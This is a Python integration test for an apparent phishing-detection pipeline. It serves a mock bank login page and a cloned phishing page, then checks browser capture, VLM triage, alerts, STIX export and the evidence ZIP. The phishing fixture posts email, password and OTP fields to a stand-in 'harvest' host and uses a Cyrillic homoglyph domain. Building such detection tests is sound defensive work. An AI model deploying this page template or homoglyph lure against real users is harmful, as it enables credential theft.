"""End-to-end integration test: local mock phishing page -> Playwright capture -> VLM triage -> API & Evidence ZIP."""

from __future__ import annotations

import io
import threading
import zipfile
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path

import pytest
from httpx import ASGITransport, AsyncClient

from copymaster.core.config import Settings
from copymaster.core.database import close_db, init_db, session_scope
from copymaster.core.models import Brand
from copymaster.core.schemas import ASNInfo, DiscoveredCandidate, DNSRecords, RDAPInfo
from copymaster.core.storage import LocalArtifactStorage
from copymaster.inspection.baseline import capture_brand_baseline
from copymaster.inspection.browser import BrowserInspector
from copymaster.main import create_app
from copymaster.pipeline import PhishHuntingPipeline

BRAND_HTML = """
<!doctype html>
<html>
<head><title>AcmeBank — Secure Online Banking</title>
<style>
  body { background: #0f172a; color: #fff; font-family: sans-serif; display:flex; justify-content:center; padding:60px; }
  .card { background: #1e293b; border-radius: 12px; padding: 32px; width: 360px; border: 2px solid #06b6d4; }
  h1 { color: #22d3ee; margin: 0 0 16px; }
  input { width: 100%; padding: 10px; margin: 8px 0; border-radius: 6px; border: 1px solid #475569; }
  button { width: 100%; padding: 10px; background: #06b6d4; color: #0f172a; font-weight: bold; border: none; border-radius: 6px; }
</style>
</head>
<body>
  <div class="card">
    <h1>AcmeBank</h1>
    <p>Sign in to manage your AcmeBank account securely.</p>
    <form method="post" action="/login">
      <input type="email" name="email" placeholder="Email address" />
      <input type="password" name="password" placeholder="Password" />
      <button type="submit">Log In</button>
    </form>
  </div>
</body>
</html>
"""

COPYMASTER_HTML = BRAND_HTML.replace(
    'action="/login"',
    'action="https://collector-drop.invalid/harvest"',
).replace(
    '<button type="submit">Log In</button>',
    '<input type="text" name="otp" placeholder="Enter 2FA OTP code" /><button type="submit">Verify Account</button>',
)


class _MockHandler(BaseHTTPRequestHandler):
    def do_GET(self):  # noqa: N802
        body = BRAND_HTML if self.path == "/brand" else COPYMASTER_HTML
        encoded = body.encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(encoded)))
        self.end_headers()
        self.wfile.write(encoded)

    def log_message(self, format, *args):  # noqa: A002
        return


@pytest.fixture()
def local_mock_server():
    server = HTTPServer(("127.0.0.1", 0), _MockHandler)
    port = server.server_address[1]
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    yield f"http://127.0.0.1:{port}"
    server.shutdown()
    server.server_close()


@pytest.mark.asyncio
async def test_full_visual_vlm_pipeline_and_api(tmp_path: Path, local_mock_server: str, monkeypatch):
    db_path = tmp_path / "test_phish.db"
    artifacts_dir = tmp_path / "artifacts"
    db_url = f"sqlite+aiosqlite:///{db_path.as_posix()}"

    settings = Settings(
        env="test",
        database_url=db_url,
        storage_backend="local",
        storage_local_dir=artifacts_dir,
        vlm_provider="mock",
        allow_private_inspect_urls=True,
        pre_score_inspect_threshold=10,
        pre_score_vlm_threshold=10,
        alert_min_score=60,
    )
    storage = LocalArtifactStorage(artifacts_dir)

    # Patch get_settings/get_storage so FastAPI endpoints use isolated temp dir
    monkeypatch.setattr("copymaster.core.config.get_settings", lambda: settings)
    monkeypatch.setattr("copymaster.core.storage.get_settings", lambda: settings)
    monkeypatch.setattr("copymaster.api.routes_domains.get_storage", lambda: storage)
    monkeypatch.setattr("copymaster.api.routes_alerts.get_storage", lambda: storage)

    await init_db(db_url)
    try:
        inspector = BrowserInspector(settings=settings, allow_private=True)
        pipeline = PhishHuntingPipeline(
            settings=settings,
            storage=storage,
            browser_inspector=inspector,
            vlm_provider="mock",
        )

        async with session_scope() as session:
            brand = Brand(
                name="AcmeBank",
                primary_domain="acmebank.example",
                keywords=["acmebank"],
                allowlist_domains=["acmebank.example"],
                tlds=["com", "xyz"],
            )
            session.add(brand)
            await session.flush()

            # 1. Capture legitimate baseline from local mock server
            await capture_brand_baseline(
                brand=brand,
                storage=storage,
                inspector=inspector,
                override_url=f"{local_mock_server}/brand",
            )
            assert brand.baseline_title == "AcmeBank — Secure Online Banking"
            assert brand.baseline_dom_simhash

            # 2. Process a newly registered Cyrillic homoglyph phishing candidate
            discovered = DiscoveredCandidate(
                domain="acmeb\u0430nk-verify.xyz",
                punycode="xn--acmebnk-verify-7kg.xyz",
                fuzzer="ct-homoglyph",
                discovery_source="ct_stream",
                brand_id=brand.id,
                tls_issuer="Let's Encrypt",
            )
            cand, insp, alert = await pipeline.process_candidate(
                session=session,
                brand=brand,
                discovered=discovered,
                dns_records=DNSRecords(
                    is_registered=True,
                    a=["198.51.100.42"],
                    mx=["mxa.mailgun.org"],
                    txt=["v=spf1 include:mailgun.org ~all"],
                ),
                rdap_info=RDAPInfo(registrar="CheapReg LLC", age_days=2),
                asn_info=ASNInfo(asn="AS64500", org="Bulletproof Host", country="NL"),
                run_inspection=True,
                run_vlm=True,
                inspect_url_override=f"{local_mock_server}/phish",
            )

            assert cand.status == "confirmed_phishing"
            assert cand.final_score >= 85
            assert insp is not None
            assert insp.has_password_field is True
            assert insp.has_otp_field is True
            assert insp.dom_similarity >= 0.70
            assert insp.vlm_verdict == "confirmed_phishing"
            assert insp.vlm_recommended_action == "initiate_takedown"
            assert alert is not None
            assert alert.severity == "critical"

            brand_id = brand.id
            cand_id = cand.id

        # 3. Verify FastAPI REST API, HTMX Dashboard, STIX 2.1, and Takedown Evidence ZIP
        app = create_app()
        async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
            health = await client.get("/healthz")
            assert health.status_code == 200

            home = await client.get("/")
            assert home.status_code == 200
            assert "AcmeBank" in home.text

            detail = await client.get(f"/domains/{cand_id}")
            assert detail.status_code == 200
            assert "confirmed_phishing" in detail.text

            stix_resp = await client.get(f"/api/brands/{brand_id}/stix")
            assert stix_resp.status_code == 200
            stix_json = stix_resp.json()
            assert stix_json["type"] == "bundle"
            assert len(stix_json["objects"]) == 1

            zip_resp = await client.get(f"/api/domains/{cand_id}/evidence.zip")
            assert zip_resp.status_code == 200
            with zipfile.ZipFile(io.BytesIO(zip_resp.content)) as zf:
                names = set(zf.namelist())
                assert "report.md" in names
                assert "evidence.json" in names
                assert "dom_snippet.txt" in names
                if insp.screenshot_key:
                    assert "candidate_screenshot.png" in names
    finally:
        await close_db()
